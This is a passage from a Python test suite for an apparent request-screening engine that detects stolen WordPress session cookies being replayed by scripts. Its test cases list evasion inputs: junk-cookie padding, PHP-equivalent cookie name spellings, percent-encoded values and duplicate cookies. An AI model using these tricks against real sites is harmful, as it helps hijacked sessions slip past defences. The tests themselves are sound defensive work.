        for cookie in ("Wordpress_Logged_In_0a1b=ada", f"{junk}; wordpress_logged_in_0a1b=ada",
                       f"wordpress_logged_in_0a1b=ada; {junk}"):
            with self.subTest(cookie=cookie[:40]):
                fresh = Engine(self.engine.policy, rulepack(), clock=lambda: 1_800_000_000.0)
                fresh.decide(req("/account", headers=browser))
                self.assertEqual(fresh.decide(req("/account", headers={**script, "Cookie": cookie})).limits,
                                 ["session-clone"])

    def test_made_up_cookies_beside_the_real_one_cant_hide_a_session(self):
        # Django reads the last copy of a cookie and PHP the first, so the real one can be either, under any name that
        # matches. A browser holds one or two such cookies, so with more than 8 names the request is stopped instead.
        script = {"User-Agent": "python-requests/2.32.3"}

        def junk(count, name="wp_in_z{}", start=0):
            return [name.format(n) + f"=junk{n}" for n in range(start, start + count)]
        cases = [("wp_in_*", "wp_in_0a1b=ada", cookies, limits, signals) for cookies, limits, signals in (
            (junk(7) + ["wp_in_0a1b=ada"], True, False), (["wp_in_0a1b=ada"] + junk(7), True, False),
            (["wp_in_0a1b=ada", "wp_in_0a1b=x"] + junk(7), True, False),
            (junk(7) + ["wp_in_0a1b=x", "wp_in_0a1b=ada"], True, False),
            (junk(8) + ["wp_in_0a1b=ada"], False, True), (["wp_in_0a1b=ada"] + junk(8), True, True),
            (junk(40) + ["wp_in_0a1b=ada"], False, True))]
        # A key with a full name has spellings too, and only PHP reads them all as one cookie.
        cases += [("wp_sid", "wp_sid=ada", junk(9, "wp.sid") + ["wp_sid=ada"] + junk(1, "wp.sid", 9), True, False),
                  ("wp_sid", "wp_sid=ada", ["wp_sid=x", "wp_sid=ada"] + junk(9, "other{}"), True, False)]
        for key, real, cookies, caught, padded in cases:
            with self.subTest(key=key, cookies="; ".join(cookies)[:60]):
                engine = Engine(load_policy({**self.POLICY, "session_keys": [key]}), rulepack(),
                                clock=lambda: 1_800_000_000.0)
                engine.decide(req("/account", headers=chrome_headers(Cookie=real)))
                d = engine.decide(req("/account", headers={**script, "Cookie": "; ".join(cookies)}))
                self.assertEqual("session-clone" in d.limits, caught)
                self.assertEqual("session_padding" in {s.key for s in d.signals}, padded)
                self.assertEqual(d.verdict, "block")

    def test_many_cookies_under_other_names_or_with_no_value_are_no_padding(self):
        engine = Engine(load_policy({**self.POLICY, "session_keys": ["wp_in_*", "sid"]}), rulepack(),
                        clock=lambda: 1_800_000_000.0)
        for cookies in ([f"pref_{n}=1" for n in range(30)], [f"wp_in_{n}=" for n in range(30)],
                        [f"wp_in_{n}=a{n}" for n in range(8)] + ["sid=1"], [f"sid={n}" for n in range(30)]):
            with self.subTest(cookies=cookies[:2]):
                d = engine.decide(req("/account", headers=chrome_headers(Cookie="; ".join(cookies))))
                self.assertEqual((d.verdict, d.signals), ("allow", []))

    def test_a_cookie_counts_under_each_spelling_that_php_reads_as_the_same_one(self):
        for key in ("wordpress_logged_in_*", "wordpress_logged_in_0a1b"):
            pol = load_policy({**self.POLICY, "session_keys": [key]})
            for cookie, same in (("wordpress.logged_in_0a1b=ada", True), ("wordpress logged in 0a1b=ada", True),
                                 ("wordpress[logged_in_0a1b=ada", True), ("wordpress_logged_in_0a1b=%61da", True),
                                 ("wordpress_logged_in_0a1b=%2561da", False), ("wordpress-logged_in_0a1b=ada", False),
                                 ("wordpress_logged_in_0a1b=a+da", False), ("wordpress_logged_in_0a1b=%zzada", False)):
                with self.subTest(key=key, cookie=cookie):
                    engine = Engine(pol, rulepack(), clock=lambda: 1_800_000_000.0)
                    engine.decide(req("/account", headers=chrome_headers(Cookie="wordpress_logged_in_0a1b=ada")))
                    d = engine.decide(req("/account", headers={"User-Agent": "python-requests/2.32.3",
                                                               "Cookie": cookie}))
                    self.assertEqual(d.limits, ["session-clone"] if same else [])
        # A header isn't decoded, because no app decodes one.
        engine = Engine(load_policy({**self.POLICY, "session_keys": ["authorization"]}), rulepack(),
                        clock=lambda: 1_800_000_000.0)
        engine.decide(req("/account", headers=chrome_headers(Authorization="Bearer abc")))
        self.assertEqual(engine.decide(req("/account", headers={"User-Agent": "python-requests/2.32.3",
                                                                "Authorization": "Bearer %61bc"})).limits, [])

    def test_a_star_goes_only_at_the_end_of_a_session_key(self):
        for name in ("*", "wordpress_*_in", "*session", "a**"):
            with self.subTest(name=name), self.assertRaises(PolicyError):
                load_policy({**self.POLICY, "session_keys": [name]})

    def test_the_session_value_is_never_stored(self):
        self.engine.decide(req("/account", headers=chrome_headers(Cookie="sessionid=abc123secret")))
        self.engine.decide(req("/x", headers={"User-Agent": "curl/8.5.0", "Cookie": "sessionid=abc123secret"}))
        stored = repr((self.engine.store._hits, self.engine.store._members, self.engine.store._flags))
        self.assertNotIn("abc123secret", stored)

    def test_a_redacted_log_value_is_no_session(self):
        # Caddy logs Authorization as REDACTED for everyone, which must not merge every client into one session.
        self.engine.decide(req("/api/me", headers=chrome_headers(Authorization="REDACTED")))
        other = {"User-Agent": "Go-http-client/1.1", "Authorization": "REDACTED"}
        self.assertEqual(self.engine.decide(req("/api/me", headers=other)).limits, [])

    def test_session_limits_need_session_keys(self):
        bad = json.loads(json.dumps(self.POLICY))
        del bad["session_keys"]
        with self.assertRaises(PolicyError):
            load_policy(bad)
        for value in ("sessionid", [""], [3]):
            bad["session_keys"] = value
            with self.subTest(value=value), self.assertRaises(PolicyError):
                load_policy(bad)


if __name__ == "__main__":
    unittest.main()
